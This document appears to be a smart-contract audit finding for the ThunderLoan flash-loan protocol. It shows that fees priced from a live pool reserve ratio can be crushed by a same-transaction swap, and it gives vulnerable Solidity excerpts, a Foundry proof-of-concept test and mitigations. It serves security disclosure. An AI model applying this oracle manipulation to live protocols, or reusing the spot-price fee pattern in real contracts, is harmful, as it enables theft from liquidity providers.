# Oracle spot-price manipulation crash: flash-loan fee collapses by orders of magnitude -> near-free flash loans / fee-DoS

## Description

`getCalculatedFee` prices the flash-loan fee with a **live AMM spot price** that can be flipped in the same
transaction by swapping the pool's reserves.

```solidity
// src/protocol/ThunderLoan.sol:247-251 — @> fee = 0.3% of spot-priced value
function getCalculatedFee(IERC20 token, uint256 amount) public view returns (uint256 fee) {
    // @> getPriceInWeth is a live reserve ratio; no TWAP, no circuit breaker
    uint256 valueOfBorrowedToken = (amount * getPriceInWeth(address(token))) / s_feePrecision;
    fee = (valueOfBorrowedToken * s_flashLoanFee) / s_feePrecision;
}
```

```solidity
// src/protocol/OracleUpgradeable.sol:19-24 — @> one call, one block, no smoothing
function getPriceInWeth(address token) public view returns (uint256) {
    address swapPoolOfToken = IPoolFactory(s_poolFactory).getPool(token);
    return ITSwapPool(swapPoolOfToken).getPriceOfOnePoolTokenInWeth();
}
```

```solidity
// src/upgradedProtocol/ThunderLoanUpgraded.sol:192-194 — @> fee fed straight into the exchange-rate step
uint256 fee = getCalculatedFee(token, amount);
// slither-disable-next-line reentrancy-vulnerabilities-2 reentrancy-vulnerabilities-3
assetToken.updateExchangeRate(fee);
```

`getPriceOfOnePoolTokenInWeth()` is the raw `reserveWeth * 1e18 / reserveToken` of the whitelisted TSwap pool.
A borrower can flash-swap a large amount of the pool's token, collapse the price, pay the now-tiny fee, and
revert the swap. No oracle security (TWAP / deviation-bound / circuit breaker) exists.

## Root Cause

The fee depends on an attacker-movable input (the pool's instantaneous reserve ratio) instead of a robust price
source. Because the fee also feeds `updateExchangeRate`, a price crush additionally forces the fee to round to
`0` — which triggers `AssetToken__ExhangeRateCanOnlyIncrease` (see separate finding on rate-step truncation)
and reverts the whole `flashloan` until the pool price recovers.

## Risk

**Likelihood**: High. Any token with a whitelisted constant-product pool (the only kind this oracle reads) is
flash-manipulable in one tx at effectively zero cost to the attacker. No privileged actor required.

**Impact**:

- Fee for a `1000 tokenA` loan collapses from `3e18` to `< 3e15` (1000x cheaper) after one same-tx swap -> the
  attacker borrows arbitrarily large amounts while LPs earn ~nothing, gutting the LP revenue model.
- If the crush drives the fee to round to `0`, every flash loan on that token reverts until the pool recovers
  (DoS overlay, combined with the rate-step truncation finding).
- This same feed is the amplifier for the exchange-rate accounting finding: a price *pump* scales the phantom
  fee credited to LP claims (v1 deposit drain).

## Proof of Concept

`test/poc/PocOracleFeeManipulation.t.sol`:

```solidity
function setUp() public {
    // whitelist tokenA; pool = 200k tokenA : 200M weth (1 tokenA = 1000 weth at seed)
    pool = new MockConstantProductPool(tokenA, weth, SEED_TOKEN, SEED_WETH);
    tokenA.mint(address(pool), SEED_TOKEN);
    weth.mint(address(pool), SEED_WETH);
    factory.createPoolFor(address(tokenA), pool);
    // ... proxy + initialize + owner whitelist ...
    // LP deposits 10_000 tokenA
}

function test_PoC_OracleManipulation_ZeroFee() public {
    uint256 honestFee = thunderLoan.getCalculatedFee(tokenA, 1000e18);
    assertGt(honestFee, 0);

    // Attacker flash-swaps 200M tokenA into the pool to crush the price (~1000x)
    tokenA.mint(attacker, 200_000_000e18);
    vm.startPrank(attacker);
    tokenA.approve(address(pool), type(uint256).max);
    pool.swapTokenForWeth(200_000_000e18);
    vm.stopPrank();

    uint256 manipulatedFee = thunderLoan.getCalculatedFee(tokenA, 1000e18);
    assertLt(manipulatedFee, honestFee / 1000, "fee collapsed by >1000x");   // PASS
}

function test_PoC_FeeZeroForSmallAmounts_CheapToken() public {
    uint256 honestFeeSmall = thunderLoan.getCalculatedFee(tokenA, 1e18);
    tokenA.mint(attacker, 200_000_000e18);
    vm.startPrank(attacker);
    tokenA.approve(address(pool), type(uint256).max);
    pool.swapTokenForWeth(200_000_000e18);
    uint256 crushedFee = thunderLoan.getCalculatedFee(tokenA, 1e18);
    vm.stopPrank();
    assertLt(crushedFee, honestFeeSmall / 1e5, "fee collapsed by >1e5");     // PASS
}
```

Run: `forge test --match-contract PocOracleFeeManipulation -vv` (both tests PASS).

## Recommended Mitigation

- Use a TWAP/EMA or a bounded price source in `getPriceInWeth` instead of the live reserve ratio, so a same-tx
  swap cannot move the fee.
- Enforce a minimum fee floor (clamp), so the fee can never round to `0` and flip into the rate-step revert.
- Price the fee in weth value and convert to underlying-token units consistently (fixes both the magnitude and
  the manipulation spread).